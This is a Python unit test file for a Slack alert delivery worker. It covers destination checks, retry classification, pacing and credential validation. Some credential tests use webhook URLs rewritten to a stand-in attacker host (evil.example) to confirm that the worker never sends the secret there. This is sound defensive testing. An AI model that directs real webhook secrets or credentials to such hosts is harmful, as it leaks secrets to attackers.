        destination = SlackDestination(mode=WEBHOOK, approved_webhook_hosts=("hooks.slack.com",))

        self.assertEqual(destination.mode, WEBHOOK)
        self.assertEqual(destination.approved_webhook_hosts, ("hooks.slack.com",))
        self.assertIsNone(destination.channel_id)

    def test_bot_destination_carries_only_the_channel(self):
        destination = SlackDestination(mode=BOT_TOKEN, channel_id="C0ALERTS")

        self.assertEqual(destination.mode, BOT_TOKEN)
        self.assertEqual(destination.channel_id, "C0ALERTS")
        self.assertEqual(destination.approved_webhook_hosts, ())

    def test_mode_specific_invariants_hold_at_construction(self):
        cases: dict[str, dict[str, Any]] = {
            "unknown mode": {"mode": "email"},
            "webhook without hosts": {"mode": WEBHOOK},
            "webhook carrying a channel": {
                "mode": WEBHOOK,
                "approved_webhook_hosts": ("hooks.slack.com",),
                "channel_id": "C0ALERTS",
            },
            "bot without a channel": {"mode": BOT_TOKEN},
            "bot with a malformed channel": {"mode": BOT_TOKEN, "channel_id": "not-a-channel"},
            "bot with a lowercase channel": {"mode": BOT_TOKEN, "channel_id": "c0alerts"},
            "bot carrying webhook hosts": {
                "mode": BOT_TOKEN,
                "channel_id": "C0ALERTS",
                "approved_webhook_hosts": ("hooks.slack.com",),
            },
        }
        for label, kwargs in cases.items():
            with self.subTest(label=label):
                with self.assertRaises(ValueError):
                    SlackDestination(**kwargs)

    def test_the_destination_carries_nothing_beyond_the_routing_facts(self):
        """A transport that cannot see the payload cannot make a routing choice."""

        self.assertEqual(
            {field.name for field in fields(SlackDestination)},
            {"mode", "channel_id", "approved_webhook_hosts"},
        )


class DestinationDerivationTests(WorkerFixture):
    """`_destination_for` reads the verified release and nothing else."""

    def test_webhook_mode_derives_hosts_from_the_release_inventory(self):
        destination = _destination_for(self.inventory, self.route)

        self.assertEqual(destination.mode, WEBHOOK)
        self.assertEqual(
            destination.approved_webhook_hosts,
            tuple(self.inventory["slack"]["approved_webhook_hosts"]),
        )

    def test_bot_mode_derives_the_channel_from_the_release_route(self):
        inventory = bot_mode_inventory(self.inventory)

        destination = _destination_for(inventory, inventory["slack"]["routes"]["shared-alerts"])

        self.assertEqual(destination.mode, BOT_TOKEN)
        self.assertEqual(destination.channel_id, BOT_CHANNEL_ID)

    def test_the_sender_receives_the_release_derived_destination(self):
        self.queued_record()

        self.process()

        self.assertEqual(len(self.sender.calls), 1)
        self.assertEqual(
            self.sender.calls[0]["destination"],
            SlackDestination(
                mode=WEBHOOK,
                approved_webhook_hosts=tuple(self.inventory["slack"]["approved_webhook_hosts"]),
            ),
        )

    def test_an_inventory_missing_its_mode_fields_is_terminal_without_a_call(self):
        """A release that cannot produce a destination never reaches a socket.

        `inventory.schema.json` constrains a route to exactly one of
        `credential_secret_id` and `channel_id`, but nothing in it ties that
        choice to `slack.delivery_mode`. A bot-token inventory whose routes are
        still webhook-shaped therefore passes schema validation and reaches the
        runtime, which is why this refusal is a real path rather than a
        defensive one. Published as an actual release so the load, hash, and
        schema checks all run first.
        """

        mismatched = copy.deepcopy(self.inventory)
        mismatched["slack"]["delivery_mode"] = BOT_TOKEN
        mismatched["slack"]["workspace_id"] = BOT_WORKSPACE_ID
        mismatched["slack"]["bot_token_secret_id"] = BOT_TOKEN_SECRET_ID
        mismatched["slack"].pop("approved_webhook_hosts", None)
        self._publish_release(inventory_body=json.dumps(mismatched).encode())
        self._build_candidate_and_request()
        self.queued_record()

        result = self.process()

        self.assertTrue(result.handled)
        self.assertEqual(result.state, FAILED_TERMINAL)
        self.assertFalse(result.performed_network_call)
        self.assertEqual(self.sender.calls, [])
        self.assertEqual(self.record().slack_response, {"response_class": "destination_unusable"})
        self.assertEqual(self.record().network_attempt_count, 0)


class SlackOutcomeTests(WorkerFixture):
    """The ADR-004 mapping from HTTP-level facts to a delivery state.

    Every test here hands the worker what a client observed — a status code, or
    a transport error plus whether request bytes went out — and never a
    preselected verdict. That is the point of the port's shape: ADR-004 permits
    an automatic retry after a transport failure only on proof that no bytes
    were sent, and a test that could name the outcome directly would pass
    whether or not the worker ever consulted the proof.
    """

    def test_a_posted_response_records_posted_with_a_ttl(self):
        self.queued_record()
        self.sender = FakeSlackSender(self.posted_response())

        result = self.process()

        self.assertTrue(result.handled)
        self.assertEqual(result.state, POSTED)
        self.assertTrue(result.performed_network_call)
        record = self.record()
        self.assertEqual(record.status, POSTED)
        self.assertIsNotNone(record.expires_at)
        self.assertIsNone(record.attempt_id)
        self.assertIsNone(record.lease_expires_at)
        self.assertIsNotNone(record.last_attempt_id)

    def test_an_authentication_error_records_failed_terminal_with_a_ttl(self):
        self.queued_record()
        self.sender = FakeSlackSender(SlackResponse(status_code=403, latency_ms=50))

        result = self.process()

        self.assertEqual(result.state, FAILED_TERMINAL)
        record = self.record()
        self.assertEqual(record.status, FAILED_TERMINAL)
        self.assertIsNotNone(record.expires_at)
        assert record.slack_response is not None
        self.assertEqual(record.slack_response["response_class"], "http_403")

    def test_a_bot_mode_error_under_http_200_is_not_read_as_success(self):
        """The Web API answers `ok: false` with a 200; the body decides."""

        self.queued_record()
        self.sender = FakeSlackSender(SlackResponse(status_code=200, slack_error="channel_not_found", latency_ms=40))

        result = self.process()

        self.assertEqual(result.state, FAILED_TERMINAL)
        record = self.record()
        assert record.slack_response is not None
        self.assertEqual(record.slack_response["response_class"], "slack_channel_not_found")

    def test_a_bot_mode_rate_limit_under_http_200_is_retryable(self):
        self.queued_record()
        self.sender = FakeSlackSender(
            SlackResponse(status_code=200, slack_error="ratelimited", latency_ms=40, retry_after_seconds=20)
        )

        result = self.process()

        self.assertEqual(result.state, FAILED_RETRYABLE)
        self.assertEqual(self.record().next_action_at, NOW_TS + 20)

    def test_a_timeout_with_bytes_in_flight_records_delivery_unknown_without_a_ttl(self):
        self.queued_record()
        self.sender = FakeSlackSender(
            SlackResponse(error_class=TransportError.TIMEOUT, bytes_sent=True, latency_ms=10000)
        )

        result = self.process()

        self.assertEqual(result.state, DELIVERY_UNKNOWN)
        record = self.record()
        self.assertEqual(record.status, DELIVERY_UNKNOWN)
        self.assertIsNone(record.expires_at)
        self.assertIsNotNone(record.last_attempt_id)
        assert record.slack_response is not None
        self.assertEqual(record.slack_response["response_class"], "transport_timeout")

    def test_a_connection_loss_with_bytes_in_flight_records_delivery_unknown(self):
        self.queued_record()
        self.sender = FakeSlackSender(
            SlackResponse(error_class=TransportError.CONNECTION_LOST, bytes_sent=True, latency_ms=5000)
        )

        result = self.process()

        self.assertEqual(result.state, DELIVERY_UNKNOWN)
        self.assertEqual(self.record().status, DELIVERY_UNKNOWN)

    def test_a_connect_failure_that_proves_no_bytes_were_sent_is_retryable(self):
        """ADR-004 permits the automatic retry only on this proof."""

        self.queued_record()
        self.sender = FakeSlackSender(
            SlackResponse(error_class=TransportError.CONNECT_FAILED, bytes_sent=False, latency_ms=30)
        )

        result = self.process()

        self.assertEqual(result.state, FAILED_RETRYABLE)
        record = self.record()
        self.assertEqual(record.status, FAILED_RETRYABLE)
        assert record.slack_response is not None
        self.assertIs(record.slack_response["bytes_sent"], False)

    def test_the_same_transport_error_without_the_proof_is_not_retryable(self):
        """The binding pair: only `bytes_sent` separates these two outcomes.

        The previous port let a client label a transport failure retryable
        directly, so a sender that mislabeled an ambiguous failure produced an
        automatic retry of a request Slack may have accepted. Holding the error
        class fixed and flipping only the proof is what shows the worker
        decides on the fact rather than on the client's say-so.
        """

        self.queued_record()
        safe = SlackResponse(error_class=TransportError.CONNECT_FAILED, bytes_sent=False, latency_ms=30)
        unsafe = SlackResponse(error_class=TransportError.CONNECT_FAILED, bytes_sent=True, latency_ms=30)

        self.sender = FakeSlackSender(safe)
        self.assertEqual(self.process().state, FAILED_RETRYABLE)

        self.setUp()
        self.queued_record()
        self.sender = FakeSlackSender(unsafe)
        self.assertEqual(self.process().state, DELIVERY_UNKNOWN)

    def test_a_response_with_a_status_code_cannot_claim_no_bytes_were_sent(self):
        """The contradiction is refused at construction, not classified."""

        with self.assertRaises(ValueError):
            SlackResponse(status_code=500, bytes_sent=False)

    def test_a_response_without_a_status_code_must_name_a_transport_error(self):
        with self.assertRaises(ValueError):
            SlackResponse(latency_ms=10)

    def test_malformed_adapter_facts_are_refused_before_the_slack_call(self):
        """Construction is the boundary, and it has to be, for one reason.

        Classification runs after `sender.post`. A response that constructs
        and then fails during `_classify` fails with the Slack call already
        made, the attempt spent, and the record still `sending` — an
        adapter bug turned into a stranded delivery. Refusing at construction
        moves every one of these to before the side effect.

        A bare string `error_class` did exactly that: it constructed, then
        raised `AttributeError` on `.value`. `status_code=True` is subtler —
        `bool` is an `int` in Python, so it passed an `isinstance` check and
        classified as the terminal `http_True`, silently discarding a delivery.
        """

        cases = {
            "string error_class": {"error_class": "connect_failed"},
            "string status_code": {"status_code": "200"},
            "boolean status_code": {"status_code": True},
            "status code out of range": {"status_code": 99},
            "negative latency": {"status_code": 200, "latency_ms": -5},
            "non-string slack_error": {"status_code": 200, "slack_error": 123},
            "empty slack_error": {"status_code": 200, "slack_error": ""},
            "non-integer retry_after": {"status_code": 429, "retry_after_seconds": "30"},
            "non-string message_ts": {"status_code": 200, "message_ts": 17},
        }
        for label, kwargs in cases.items():
            with self.subTest(case=label):
                with self.assertRaises(ValueError):
                    SlackResponse(**kwargs)  # type: ignore[arg-type]

    def test_the_well_formed_equivalents_are_all_accepted(self):
        """The paired case: the checks reject shapes, not the port."""

        SlackResponse(error_class=TransportError.CONNECT_FAILED, bytes_sent=False)
        SlackResponse(status_code=200, latency_ms=0)
        SlackResponse(status_code=200, slack_error="ratelimited", retry_after_seconds=30)
        SlackResponse(status_code=200, message_ts="1234567890.123456")
        SlackResponse(status_code=599)

    def test_a_server_error_records_failed_retryable_with_a_future_next_action(self):
        self.queued_record()
        self.sender = FakeSlackSender(SlackResponse(status_code=503, latency_ms=200))

        result = self.process()

        self.assertEqual(result.state, FAILED_RETRYABLE)
        record = self.record()
        self.assertEqual(record.status, FAILED_RETRYABLE)
        self.assertIsNotNone(record.next_action_at)
        self.assertGreater(record.next_action_at, NOW_TS)
        self.assertIsNone(record.expires_at)

    def test_a_429_honors_a_bounded_retry_after(self):
        self.queued_record()
        self.sender = FakeSlackSender(SlackResponse(status_code=429, latency_ms=100, retry_after_seconds=30))

        result = self.process()

        self.assertEqual(result.state, FAILED_RETRYABLE)
        record = self.record()
        self.assertEqual(record.status, FAILED_RETRYABLE)
        self.assertEqual(record.next_action_at, NOW_TS + 30)

    def test_a_429_retry_after_is_capped_at_max_retry_after_seconds(self):
        self.queued_record()
        self.sender = FakeSlackSender(SlackResponse(status_code=429, latency_ms=100, retry_after_seconds=9999))

        self.process()

        record = self.record()
        max_retry_after = self.inventory["slack"]["rate_control"]["max_retry_after_seconds"]
        self.assertEqual(record.next_action_at, NOW_TS + max_retry_after)

    def test_a_429_without_a_usable_retry_after_falls_back_to_backoff(self):
        self.queued_record()
        self.sender = FakeSlackSender(SlackResponse(status_code=429, latency_ms=100, retry_after_seconds=0))

        result = self.process()

        self.assertEqual(result.state, FAILED_RETRYABLE)
        self.assertGreater(self.record().next_action_at, NOW_TS)

    def test_an_exhausted_retry_budget_escalates_to_failed_terminal(self):
        self.queued_record(network_attempt_count=4)
        self.sender = FakeSlackSender(SlackResponse(status_code=503, latency_ms=200))

        result = self.process()

        self.assertEqual(result.state, FAILED_TERMINAL)
        record = self.record()
        self.assertEqual(record.status, FAILED_TERMINAL)
        self.assertEqual(record.network_attempt_count, 5)
        assert record.slack_response is not None
        self.assertIs(record.slack_response["attempts_exhausted"], True)

    def test_a_lost_outcome_write_reports_the_durable_state_and_advances_pacing(self):
        """A lost write is not evidence the message is finished.

        The claim was superseded between the Slack call and the write, so this
        worker's view is stale by construction. It rereads rather than
        acknowledging on the strength of a write it knows it lost, and pacing
        advances regardless because the destination was called.
        """

        self.queued_record()
        self.sender = FakeSlackSender(self.posted_response())
        self.store.record_outcome = lambda *a, **kw: False  # type: ignore[method-assign]

        result = self.process()

        # The record is left `sending` by the failed write, which is
        # outstanding work, so the message goes back in `batchItemFailures`.
        self.assertFalse(result.handled)
        self.assertEqual(result.state, "sending")
        self.assertTrue(result.performed_network_call)
        assert result.reason is not None
        self.assertIn("outcome write lost", result.reason)

        pace = self.store.get_pace(self.destination_key)
        self.assertIsNotNone(pace)
        assert pace is not None
        min_interval = self.inventory["slack"]["rate_control"]["per_destination_min_interval_seconds"]
        self.assertEqual(pace.next_allowed_at, NOW_TS + min_interval)

    def test_a_pre_call_lost_write_also_rereads_and_reports_no_network_call(self):
        """The pre-call branch must not acknowledge on a write it lost either.

        The post-call branch rereads; this one used to return `handled=True`
        with no state, dropping a message whose record was still `sending`.
        `performed_network_call` stays false because these paths contact
        nothing, and claiming otherwise would put an attempt in the operator's
        record that never happened.
        """

        self.credentials = RecordingCredentials({}, fail_on=self.route["credential_secret_id"])
        self.queued_record()
        self.store.record_outcome = lambda *a, **kw: False  # type: ignore[method-assign]

        result = self.process(credentials=self.credentials)

        self.assertFalse(result.handled)
        self.assertEqual(result.state, "sending")
        self.assertFalse(result.performed_network_call)
        assert result.reason is not None
        self.assertIn("outcome write lost", result.reason)
        self.assertEqual(self.sender.calls, [])

    def test_a_lost_outcome_write_over_a_resolved_record_is_acknowledged(self):
        """Somebody recorded an outcome, so the message really is finished."""

        self.queued_record()
        self.sender = FakeSlackSender(self.posted_response())
        store = self.store

        def superseded(*args, **kwargs):
            store._deliveries[self.key] = replace(
                store._deliveries[self.key],
                status=POSTED,
                attempt_id=None,
                lease_expires_at=None,
                next_action_at=None,
                expires_at=NOW_TS + 86400,
            )
            return False

        self.store.record_outcome = superseded  # type: ignore[method-assign]

        result = self.process()

        self.assertTrue(result.handled)
        self.assertEqual(result.state, POSTED)
        self.assertTrue(result.performed_network_call)

    def test_a_sender_that_raises_is_recorded_as_delivery_unknown(self):
        self.queued_record()
        self.sender = RaisingSlackSender()  # type: ignore[assignment]

        result = self.process()

        self.assertTrue(result.handled)
        self.assertEqual(result.state, DELIVERY_UNKNOWN)
        self.assertTrue(result.performed_network_call)
        record = self.record()
        self.assertEqual(record.status, DELIVERY_UNKNOWN)
        self.assertIsNone(record.expires_at)
        self.assertIsNotNone(record.last_attempt_id)


class RetrySafetyProofTests(unittest.TestCase):
    """ADR-004's retry condition, at the two places it can be subverted.

    A transport failure may retry automatically only on proof that no request
    bytes were sent. Two things can defeat that: a value that is neither true
    nor false being read as the proof, and a failure class that never sends
    bytes but is not safe to repeat.
    """

    def classify(self, response):
        state, label, _ = _classify(response, max_retry_after_seconds=900)
        return state, label

    def test_a_non_boolean_bytes_sent_is_refused_at_construction(self):
        """`None` is "I could not tell", and must not read as the proof.

        Every falsy value would otherwise satisfy a truthiness check and
        authorize an automatic retry. An adapter that cannot determine whether
        bytes went out is the realistic source of one.
        """

        for value in (None, 0, "", "false"):
            with self.subTest(bytes_sent=value):
                with self.assertRaises(ValueError):
                    SlackResponse(error_class=TransportError.CONNECT_FAILED, bytes_sent=value)  # type: ignore[arg-type]

    def test_both_booleans_are_still_accepted(self):
        for value in (True, False):
            with self.subTest(bytes_sent=value):
                SlackResponse(error_class=TransportError.CONNECT_FAILED, bytes_sent=value)

    def test_only_pre_request_failures_can_retry(self):
        """The allowlist, class by class, with the proof held constant.

        `bytes_sent=False` throughout, so the class alone decides. A failure
        that happens once the request is in flight cannot honestly report
        this, and if one does the answer is still `delivery_unknown` rather
        than a retry of work Slack may hold.
        """

        expected = {
            TransportError.CONNECT_FAILED: FAILED_RETRYABLE,
            TransportError.TLS_FAILED: FAILED_RETRYABLE,
            TransportError.MALFORMED_URL: FAILED_TERMINAL,
            TransportError.TIMEOUT: DELIVERY_UNKNOWN,
            TransportError.READ_FAILED: DELIVERY_UNKNOWN,
            TransportError.CONNECTION_LOST: DELIVERY_UNKNOWN,
        }
        self.assertEqual(set(expected), set(TransportError), "a transport class has no documented outcome")
        for error_class, state in expected.items():
            with self.subTest(error_class=error_class):
                observed, _ = self.classify(SlackResponse(error_class=error_class, bytes_sent=False))
                self.assertEqual(observed, state)

    def test_a_malformed_url_never_retries_despite_sending_nothing(self):
        """It sends no bytes, so the proof holds — and it is still terminal.

        Retrying on the proof alone would spin a configuration error to the
        attempt ceiling before escalating. The URL comes from the credential
        or the release and needs a human either way.
        """

        state, label = self.classify(SlackResponse(error_class=TransportError.MALFORMED_URL, bytes_sent=False))

        self.assertEqual(state, FAILED_TERMINAL)
        self.assertEqual(label, "transport_malformed_url")

    def test_a_pre_request_failure_claiming_bytes_were_sent_is_unknown(self):
        """The class is necessary but not sufficient; the proof is also required."""

        state, _ = self.classify(SlackResponse(error_class=TransportError.CONNECT_FAILED, bytes_sent=True))

        self.assertEqual(state, DELIVERY_UNKNOWN)


class PacingTests(WorkerFixture):
    """ADR-015: destination pacing gates and follows every Slack call."""

    def test_a_destination_not_yet_allowed_is_returned_retryable_without_a_slack_call(self):
        self.queued_record()
        from aws_public_change_feed.outbox import DeliveryPace

        self.store._paces[self.destination_key] = DeliveryPace(
            destination_key=self.destination_key,
            next_allowed_at=NOW_TS + 60,
            version=1,
        )

        result = self.process()

        self.assertEqual(result.state, FAILED_RETRYABLE)
        self.assertFalse(result.performed_network_call)
        self.assertEqual(self.sender.calls, [])
        record = self.record()
        self.assertEqual(record.status, FAILED_RETRYABLE)
        self.assertEqual(record.next_action_at, NOW_TS + 60)

    def test_a_posted_response_advances_destination_pacing(self):
        self.queued_record()
        self.sender = FakeSlackSender(self.posted_response())

        self.process()

        pace = self.store.get_pace(self.destination_key)
        self.assertIsNotNone(pace)
        min_interval = self.inventory["slack"]["rate_control"]["per_destination_min_interval_seconds"]
        assert pace is not None
        self.assertEqual(pace.next_allowed_at, NOW_TS + min_interval)
        self.assertEqual(pace.last_response_class, "http_200")

    def test_lease_retry_and_pacing_use_their_own_phase_times(self):
        self.queued_record()
        clock = MutableClock(NOW)
        original_get_pace = self.store.get_pace
        original_claim = self.store.claim_sending
        captured: dict[str, int] = {}

        def delayed_get_pace(destination_key):
            clock.advance(10)
            return original_get_pace(destination_key)

        def capturing_claim(candidate_id, **kwargs):
            captured["lease_expires_at"] = kwargs["lease_expires_at"]
            return original_claim(candidate_id, **kwargs)

        self.store.get_pace = delayed_get_pace  # type: ignore[method-assign]
        self.store.claim_sending = capturing_claim  # type: ignore[assignment]
        self.sender = AdvancingSlackSender(
            SlackResponse(status_code=429, latency_ms=3000, retry_after_seconds=30),
            clock,
            3,
        )

        result = self.process(clock=clock)

        self.assertEqual(result.state, FAILED_RETRYABLE)
        self.assertEqual(captured["lease_expires_at"], NOW_TS + 10 + 30)
        self.assertEqual(self.record().next_action_at, NOW_TS + 13 + 30)
        pace = self.store.get_pace(self.destination_key)
        assert pace is not None
        self.assertEqual(pace.next_allowed_at, NOW_TS + 13 + 30)

    def test_resolved_ttl_starts_after_the_network_call(self):
        self.queued_record()
        clock = MutableClock(NOW)
        self.sender = AdvancingSlackSender(self.posted_response(), clock, 7)

        self.process(clock=clock)

        self.assertEqual(
            self.record().expires_at,
            NOW_TS + 7 + self.config["state_retention"]["delivery_state_ttl_days"] * 86400,
        )

    def test_production_defaults_derive_attempt_budget_and_ttl_from_the_exact_release(self):
        maximum = self.inventory["slack"]["rate_control"]["max_network_attempts"]
        self.queued_record(network_attempt_count=maximum - 1)
        self.sender = FakeSlackSender(SlackResponse(status_code=500, latency_ms=100))

        result = self.process(max_network_attempts=None, delivery_state_ttl_days=None)

        self.assertEqual(result.state, FAILED_TERMINAL)
        self.assertEqual(self.record().network_attempt_count, maximum)
        self.assertEqual(
            self.record().expires_at,
            NOW_TS + self.config["state_retention"]["delivery_state_ttl_days"] * 86400,
        )


class CredentialTests(WorkerFixture):
    """A missing, mismatched, or unsafe credential never reaches Slack."""

    def test_a_credential_read_failure_records_failed_terminal(self):
        self.queued_record()
        self.credentials = RecordingCredentials(
            {},
            fail_on=self.route["credential_secret_id"],
        )

        result = self.process()

        self.assertEqual(result.state, FAILED_TERMINAL)
        record = self.record()
        self.assertEqual(record.status, FAILED_TERMINAL)
        self.assertIsNotNone(record.expires_at)
        self.assertEqual(self.sender.calls, [])

    def test_a_webhook_secret_on_an_unapproved_host_is_never_sent(self):
        """Chapter 04's incoming-webhook controls, applied to the secret value.

        The URL is the credential, so it exists in no release artifact and
        publication-time validation can never see it. Before this check the
        worker read whatever the secret container held and handed it straight
        to the sender: a webhook rewritten to an attacker's host produced a
        real network call and a recorded `posted`.
        """

        self.credentials = RecordingCredentials(
            {self.route["credential_secret_id"]: SlackCredential(WEBHOOK, "http://evil.example/services/T/B/S")}
        )
        self.queued_record()

        result = self.process()

        self.assertEqual(result.state, FAILED_TERMINAL)
        self.assertFalse(result.performed_network_call)
        self.assertEqual(self.sender.calls, [])
        record = self.record()
        assert record.slack_response is not None
        self.assertEqual(record.slack_response["response_class"], "webhook_url_rejected")

    def test_a_webhook_secret_on_an_https_but_unapproved_host_is_never_sent(self):
        self.credentials = RecordingCredentials(
            {self.route["credential_secret_id"]: SlackCredential(WEBHOOK, "https://evil.example/services/T/B/S")}
        )
        self.queued_record()

        result = self.process()

        self.assertEqual(result.state, FAILED_TERMINAL)
        self.assertEqual(self.sender.calls, [])

    def test_a_webhook_secret_without_the_services_path_is_never_sent(self):
        self.credentials = RecordingCredentials(
            {self.route["credential_secret_id"]: SlackCredential(WEBHOOK, "https://hooks.slack.com/not-services/T/B/S")}
        )
        self.queued_record()

        result = self.process()

        self.assertEqual(result.state, FAILED_TERMINAL)
        self.assertEqual(self.sender.calls, [])

    def test_the_rejection_record_does_not_carry_the_webhook_url(self):
        """Chapter 04: never log the URL. It is the secret."""

        secret_url = "https://evil.example/services/TOPSECRET/BOTSECRET/SIGNINGSECRET"
        self.credentials = RecordingCredentials(
            {self.route["credential_secret_id"]: SlackCredential(WEBHOOK, secret_url)}
        )
        self.queued_record()

        result = self.process()

        record = self.record()
        self.assertNotIn("SIGNINGSECRET", json.dumps(record.slack_response))
        self.assertNotIn("SIGNINGSECRET", result.reason or "")
        self.assertNotIn("evil.example", result.reason or "")

    def test_a_credential_of_the_wrong_kind_is_never_sent(self):
        """The secret container is mutable state no schema governs."""

        self.credentials = RecordingCredentials(
            {self.route["credential_secret_id"]: SlackCredential(BOT_TOKEN, "xoxb-not-a-webhook")}
        )
        self.queued_record()

        result = self.process()

        self.assertEqual(result.state, FAILED_TERMINAL)
        self.assertEqual(self.sender.calls, [])
        record = self.record()
        assert record.slack_response is not None
        self.assertEqual(record.slack_response["response_class"], "credential_kind_mismatch")

    def test_a_valid_webhook_secret_still_reaches_the_sender(self):
        """The check is a gate, not a wall: the committed secret passes it."""

        self.queued_record()

        result = self.process()

        self.assertEqual(result.state, POSTED)
        self.assertEqual(len(self.sender.calls), 1)


class TransientCredentialTests(WorkerFixture):
    """A store that could not answer must not destroy deliverable work.

    Nothing about the candidate, the release, or the credential is known to be
    wrong when Secrets Manager throttles, so the record is rescheduled rather
    than resolved. Every assertion below follows from no Slack call having
    happened: the network-attempt budget is untouched because chapter 06 reserves
    it for attempts that reach Slack, and destination pacing is untouched because
    this destination was never called and one store's outage must not throttle
    unrelated work.
    """

    class UnavailableCredentials:
        def __init__(self, error=None):
            self.calls = []
            self._error = error or CredentialUnavailable(
                "secrets_manager: read did not complete, error code Throttling"
            )

        def read(self, secret_id):
            self.calls.append(secret_id)
            raise self._error

    def test_a_transient_read_records_failed_retryable_without_a_slack_call(self):
        self.queued_record()
        credentials = self.UnavailableCredentials()

        result = self.process(credentials=credentials)

        self.assertTrue(result.handled)
        self.assertEqual(result.state, FAILED_RETRYABLE)
        self.assertFalse(result.performed_network_call)
        self.assertEqual(self.sender.calls, [])
        self.assertEqual(credentials.calls, [self.route["credential_secret_id"]])

    def test_the_network_attempt_budget_is_untouched(self):
        self.queued_record(network_attempt_count=3)

        self.process(credentials=self.UnavailableCredentials())

        self.assertEqual(self.record().network_attempt_count, 3)

    def test_destination_pacing_is_not_advanced(self):
        self.queued_record()

        self.process(credentials=self.UnavailableCredentials())

        self.assertIsNone(self.store.get_pace(self.destination_key))

    def test_the_record_is_rescheduled_with_a_bounded_future_delay(self):
        self.queued_record()

        self.process(credentials=self.UnavailableCredentials())

        record = self.record()
        self.assertEqual(record.status, FAILED_RETRYABLE)
        assert record.next_action_at is not None
        delay = record.next_action_at - NOW_TS
        self.assertGreater(delay, 0)
        self.assertLessEqual(delay, self.inventory["slack"]["rate_control"]["max_retry_after_seconds"])

    def test_the_delay_is_deterministic_for_the_same_record(self):
        first = self.retry_delay_for(generation=1)
        again = self.retry_delay_for(generation=1)

        self.assertEqual(first, again)

    def test_a_later_dispatch_generation_backs_off_further(self):
        """`dispatch_generation` is the ordinal, so successive retries grow."""

        early = self.retry_delay_for(generation=1)
        later = self.retry_delay_for(generation=6)

        self.assertGreater(later, early)

    def retry_delay_for(self, *, generation):
        self.store = InMemoryOutboxStore()
        self.queued_record(dispatch_generation=generation)
        self.process(credentials=self.UnavailableCredentials())
        record = self.record()
        assert record.next_action_at is not None
        return record.next_action_at - NOW_TS

    def test_a_record_without_a_generation_still_reschedules(self):
        self.queued_record(dispatch_generation=None)

        result = self.process(credentials=self.UnavailableCredentials())

        self.assertEqual(result.state, FAILED_RETRYABLE)
        assert self.record().next_action_at is not None

    def test_the_active_dispatch_claim_is_cleared_for_the_next_generation(self):
        """Otherwise SQS deduplication would suppress the retry."""

        generation = 2
        self.queued_record(
            dispatch_generation=generation,
            dispatch_id=queue_dispatch_id(self.request["request_id"], generation),
        )

        self.process(credentials=self.UnavailableCredentials())

        self.assertIsNone(self.record().dispatch_id)

    def test_the_record_receives_no_ttl(self):
        """Outstanding work the dispatcher still needs must not expire."""

        self.queued_record()

        self.process(credentials=self.UnavailableCredentials())

        self.assertIsNone(self.record().expires_at)

    def test_a_bounded_response_class_is_stored_without_provider_detail(self):
        self.queued_record()
        credentials = self.UnavailableCredentials(
            CredentialUnavailable("secrets_manager: read did not complete, error code ThrottlingException")
        )

        self.process(credentials=credentials)

        self.assertEqual(self.record().slack_response, {"response_class": "credential_unavailable"})

    def test_a_permanent_read_is_still_terminal(self):
        """The split must not turn every credential failure into a retry."""

        self.queued_record()

        result = self.process(credentials=RecordingCredentials({}, fail_on=self.route["credential_secret_id"]))

        self.assertEqual(result.state, FAILED_TERMINAL)
        self.assertEqual(self.record().slack_response, {"response_class": "credential_read_error"})

    def test_a_lost_outcome_write_reports_no_network_call(self):
        self.queued_record()
        store = self.store

        class LosingStore:
            def __getattr__(self, name):
                return getattr(store, name)

            def record_outcome(self, *args, **kwargs):
                return False

        result = self.process(store=LosingStore(), credentials=self.UnavailableCredentials())

        self.assertFalse(result.performed_network_call)


class AwsCredentialClassificationIntegrationTests(WorkerFixture):
    """One AWS reader outcome traced through the worker, with its permanent pair."""

    def reader(self, code: str) -> tuple[SecretsManagerCredentialReader, FailingSecretsManager]:
        client = FailingSecretsManager(code)
        return SecretsManagerCredentialReader(client, kind=WEBHOOK), client

    def test_an_expired_aws_session_token_preserves_the_delivery(self):
        generation = 2
        self.queued_record(
            network_attempt_count=3,
            dispatch_generation=generation,
            dispatch_id=queue_dispatch_id(self.request["request_id"], generation),
        )
        credentials, client = self.reader("ExpiredTokenException")

        result = self.process(credentials=credentials)

        record = self.record()
        self.assertTrue(result.handled)
        self.assertEqual(result.state, FAILED_RETRYABLE)
        self.assertFalse(result.performed_network_call)
        self.assertEqual(client.calls, [{"SecretId": self.route["credential_secret_id"]}])
        self.assertEqual(self.sender.calls, [])
        self.assertEqual(record.network_attempt_count, 3)
        self.assertEqual(record.slack_response, {"response_class": "credential_unavailable"})
        self.assertIsNone(record.expires_at)
        self.assertIsNone(record.dispatch_id)
        self.assertIsNone(self.store.get_pace(self.destination_key))
        assert record.next_action_at is not None
        delay = record.next_action_at - NOW_TS
        self.assertGreater(delay, 0)
        self.assertLessEqual(delay, self.inventory["slack"]["rate_control"]["max_retry_after_seconds"])

    def test_an_iam_denial_remains_terminal(self):
        self.queued_record(network_attempt_count=3)
        credentials, client = self.reader("AccessDeniedException")

        result = self.process(credentials=credentials)

        record = self.record()
        self.assertTrue(result.handled)
        self.assertEqual(result.state, FAILED_TERMINAL)
        self.assertFalse(result.performed_network_call)
        self.assertEqual(client.calls, [{"SecretId": self.route["credential_secret_id"]}])
        self.assertEqual(self.sender.calls, [])
        self.assertEqual(record.network_attempt_count, 3)
        self.assertEqual(record.slack_response, {"response_class": "credential_read_error"})
        self.assertIsNone(record.next_action_at)
        self.assertIsNotNone(record.expires_at)


class BotTokenContentTests(WorkerFixture):
    """The stored value's kind is proved by content, not by configuration."""

    def setUp(self):
        super().setUp()
        # Published once. Republishing per case would need a later promotion
        # stamp, and the forward-time rule refuses two at the same instant.
        self._publish_release(inventory_body=json.dumps(bot_mode_inventory(self.inventory)).encode())
        self._build_candidate_and_request()

    def bot_credentials(self, value):
        return RecordingCredentials({BOT_TOKEN_SECRET_ID: SlackCredential(BOT_TOKEN, value)})

    def test_a_valid_bot_token_reaches_the_sender(self):
        credentials = self.bot_credentials("xoxb-PLACEHOLDER-NOT-A-REAL-TOKEN-0123456789")
        self.queued_record()

        result = self.process(credentials=credentials)

        self.assertEqual(result.state, POSTED)
        self.assertEqual(len(self.sender.calls), 1)

    def test_a_webhook_url_stored_as_a_bot_token_is_terminal(self):
        """The configured kind agrees with the release here, so only content catches it."""

        credentials = self.bot_credentials("https://hooks.slack.com/services/TPLACEHOLDER/BPLACEHOLDER/NotReal000")
        self.queued_record()

        result = self.process(credentials=credentials)

        self.assertTrue(result.handled)
        self.assertEqual(result.state, FAILED_TERMINAL)
        self.assertFalse(result.performed_network_call)
        self.assertEqual(self.sender.calls, [])
        self.assertEqual(self.record().slack_response, {"response_class": "bot_token_rejected"})

